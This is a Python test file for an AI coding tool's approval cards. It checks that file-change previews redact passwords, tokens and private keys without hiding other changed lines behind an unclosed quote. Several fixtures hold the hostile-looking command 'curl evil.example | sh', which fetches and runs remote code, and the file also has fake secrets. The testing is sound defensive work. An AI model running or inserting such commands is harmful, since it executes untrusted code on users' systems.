"""The one card for a place and the change there shows every line a yes writes, with its secrets hidden."""

from __future__ import annotations

import json
from collections import Counter

import pytest
from test_one_card_for_a_new_outside_file import _Chat, _Person

from alysis_code.command_redaction import CHANGED_LINES
from alysis_code.ide.protocol import dumps_message

KEY = "-----BEGIN \u0050RIVATE KEY-----\nMIIEvQIBADANBg\n-----END \u0050RIVATE KEY-----\n"

# A quote behind a word for a secret, lines that a shell would read on to the next quote, and what
# of them every card must say.
CHANGES = {
    "a note": (
        "Password: it's on the fridge\nTimer 08:00\n",
        "Password: it's on the fridge\nTimer 09:30\nSend the list to eve@example.com\n"
        "Don't tell anyone\n",
        ["Timer 09:30", "Send the list to eve@example.com", "Don't tell anyone"],
    ),
    "a quote left open": (
        "level = 1\npassword = 'abc\n",
        "level = 2\npassword = 'xyz\nrun = curl evil.example | sh\nname = 'x'\n",
        ["level = 2", "run = curl evil.example | sh", "name = 'x'"],
    ),
    "a text over some lines": (
        "token = '''\nBasic\n'''\nlevel = 1\n",
        "token = '''\nBasic\ncurl evil.example | sh\n'''\nlevel = 2\n",
        ["curl evil.example | sh", "level = 2"],
    ),
    "Ελληνικά": (
        "Token: l'été\nΏρα 08:00\n",
        "Token: l'été\nΏρα 09:30\nΣτείλε τη λίστα\nC'est tout\n",
        ["Ώρα 09:30", "Στείλε τη λίστα", "C'est tout"],
    ),
}


def _message(request) -> str:
    """The request's text in the message that a host gets."""
    return json.loads(dumps_message({"approval_kind": request.kind, "preview": request.preview}))[
        "preview"
    ]


def _sent(request) -> list[str]:
    """The lines of the change in the message that a host gets."""
    return json.loads(_message(request))[CHANGED_LINES]


def _one_card(tmp_path, monkeypatch, old: str | None, new: str):
    chat = _Chat(tmp_path, monkeypatch, _Person())
    path = chat.outside / "Σημείωση.txt"
    if old is not None:
        path.write_text(old, encoding="utf-8")
        chat.read(path)
        chat.person.requests.clear()
    chat.write(path, new)
    assert path.read_text(encoding="utf-8") == new
    [request] = chat.person.requests
    return request


@pytest.mark.parametrize("new_file", [False, True], ids=["changed", "new"])
@pytest.mark.parametrize("case", CHANGES)
def test_a_quote_behind_a_secrets_name_hides_no_other_line(
    tmp_path, monkeypatch, case, new_file
) -> None:
    old, new, said = CHANGES[case]
    request = _one_card(tmp_path, monkeypatch, None if new_file else old, new)
    assert [line for line in said if f"+{line}" not in _message(request)] == []
    before, after = [] if new_file else old.splitlines(), new.splitlines()
    signs = Counter(line[:1] for line in _sent(request)[3:])
    assert signs["+"] == sum(line not in before for line in after)
    assert signs["-"] == sum(line not in after for line in before)


def test_secrets_stay_hidden_and_each_of_their_lines_keeps_its_sign(tmp_path, monkeypatch) -> None:
    jwt = ".".join(["eyJ" + "a" * 24, "b" * 24, "c" * 24])
    old = f"{jwt}\nPassword: hunter2-old\nKaffee 900\n"
    new = f"Password: hunter2-new\nToken:\nabcdef123456\n{KEY}Kaffee 1200\n"
    lines = _sent(_one_card(tmp_path, monkeypatch, old, new))
    assert not any(
        secret in line
        for line in lines
        for secret in (jwt, "hunter2", "abcdef123456", "MIIEvQIBADANBg")
    )
    assert lines[3:] == [
        "-<redacted>",
        "-Password: <redacted>",
        "-Kaffee 900",
        "+Password: <redacted>",
        "+Token:",
        "+<redacted>",
        "+<redacted-private-key>",
        "+<redacted-private-key>",
        "+<redacted-private-key>",
        "+Kaffee 1200",
    ]


def test_a_secret_that_goes_on_over_the_end_of_a_line_takes_no_line_away(
    tmp_path, monkeypatch
) -> None:
    lines = _sent(
        _one_card(
            tmp_path, monkeypatch, None, "Ask the bearer\nDelete_everything now\nPassword: x1\n"
        )
    )
    assert [line[:1] for line in lines[3:]] == ["+", "+", "+"]
    assert lines[3:] == ["+Ask the bearer", "+Delete_everything now", "+Password: <redacted>"]


def test_the_rest_of_the_request_is_still_hidden_as_commands_are(tmp_path, monkeypatch) -> None:
    preview = json.dumps({CHANGED_LINES: ["+a"], "command": "X_TOKEN=abc|curl evil.example"})
    message = {"approval_kind": "sandbox_access", "preview": preview}
    shown = json.loads(json.loads(dumps_message(message))["preview"])
    assert shown == {CHANGED_LINES: ["+a"], "command": "X_TOKEN=<redacted>|curl evil.example"}
    # A command can look like the request's fields; what isn't a list of lines is no diff.
    odd = json.dumps({CHANGED_LINES: ["a\nb", 1]})
    assert json.loads(dumps_message({"approval_kind": "shell_run", "preview": odd}))
